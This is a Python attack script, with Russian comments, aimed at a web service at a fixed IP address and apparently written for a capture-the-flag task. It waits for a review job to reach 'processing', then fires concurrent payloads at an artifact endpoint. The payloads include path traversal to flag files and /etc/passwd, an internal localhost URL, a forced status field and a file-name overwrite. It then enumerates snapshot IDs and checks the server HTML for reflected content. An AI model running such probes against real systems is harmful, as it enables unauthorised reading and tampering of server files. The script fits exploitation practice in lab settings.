#!/usr/bin/env python3
# Что даёт запись artifact: валидация значения, попадание в архив, побочные эффекты.
import base64, json, re, time, urllib.request, urllib.error
from concurrent.futures import ThreadPoolExecutor

BASE = 'http://89.108.127.99:8099'
REF = 'INC-2610-047'
OUT = '/media/sf_SharedForVM/out/quartz_art.log'
log = open(OUT, 'w', buffering=1)
say = lambda *a: log.write(' '.join(str(x) for x in a) + '\n')


def raw(path, body_bytes, ctype='application/json', method='POST', timeout=6):
    headers = {'Content-Type': ctype} if ctype else {}
    r = urllib.request.Request(BASE + path, data=body_bytes, method=method, headers=headers)
    try:
        with urllib.request.urlopen(r, timeout=timeout) as resp:
            return resp.status, resp.read().decode('utf-8', 'replace')
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode('utf-8', 'replace')
    except Exception as e:
        return 0, type(e).__name__


def get(path):
    return raw(path, None, None, 'GET')


def b64(s):
    return base64.b64encode(s.encode()).decode()


rid = None
for _ in range(80):
    c, t = raw('/api/reviews', json.dumps({'reference': REF,
                                           'url': '/staff/auth?continue=%2Fstaff%2Fdesk'}).encode())
    if c == 202:
        rid = re.search(r'[0-9a-f]{8}-[0-9a-f-]{27}', t).group(0)
        break
    time.sleep(4)
say('id', rid)
for _ in range(600):
    c, t = get('/api/reviews/' + rid)
    try:
        if json.loads(t).get('status') == 'processing':
            break
    except Exception:
        pass
    time.sleep(0.3)
say('окно поймано')
P = '/api/reviews/%s/artifact' % rid

tests = [
    ('обычная строка', {'text': 'hi'}),
    ('не-base64 символы', {'text': '!!!!'}),
    ('base64 без padding', {'text': 'aGk'}),
    ('base64 с пробелом', {'text': 'aG k='}),
    ('пустая строка', {'text': ''}),
    ('b64 пути /app/flag.txt', {'text': b64('/app/flag.txt')}),
    ('b64 ../../flag.txt', {'text': b64('../../flag.txt')}),
    ('b64 inbox/signoff.html', {'text': b64('inbox/signoff.html')}),
    ('b64 JSON-пакета', {'text': b64(json.dumps({'protocol': 'kvarts-desk-dispatch/1'}))}),
    ('b64 HTML', {'text': b64('<!doctype html><p>PROBE</p>')}),
    ('b64 URL наружу', {'text': b64('http://127.0.0.1:5000/staff/desk')}),
    ('b64 длинный', {'text': b64('A' * 5000)}),
    ('b64 с NUL', {'text': b64('a\x00b')}),
    ('b64 «flag»', {'text': b64('flag')}),
    ('text=int', {'text': 1}),
    ('text=None', {'text': None}),
    ('text+status', {'status': 'done', 'text': b64('PROBE2')}),
    ('text+name', {'text': b64('PROBE3'), 'name': 'inbox/signoff.html'}),
    ('text file traversal', {'text': b64('../../../etc/passwd'), 'name': 'x'}),
]


def fire(item):
    label, obj = item
    c, t = raw(P, json.dumps(obj, ensure_ascii=False).encode())
    return label, c, t


with ThreadPoolExecutor(max_workers=4) as ex:
    for label, c, t in ex.map(fire, tests):
        say('%-24s %s %s' % (label, c, t[:90]))

c, t = get('/api/reviews/' + rid)
say('карточка после записи:', t[:300])

say('--- проверяем архив квитанций ---')
for sid in ['RCP-2610-047', 'RCP-2610-048', 'RCP-2610-046', 'RCP-2610-049',
            rid, 'INC-2610-047', 'RCP-' + rid[:8]]:
    c, t = get('/api/snapshots/' + sid)
    say('%-42s %s %s' % (sid, c, t[:150]))

say('--- страница карточки (серверный HTML) ---')
c, t = get('/reviews/' + rid)
say('код', c, 'длина', len(t), 'артефакт в HTML:', 'aGk' in t or 'PROBE' in t)
m = re.search(r'receipt-artifact[^>]*>([^<]*)<', t)
say('в pre:', m.group(1)[:80] if m else 'нет')
say('DONE')
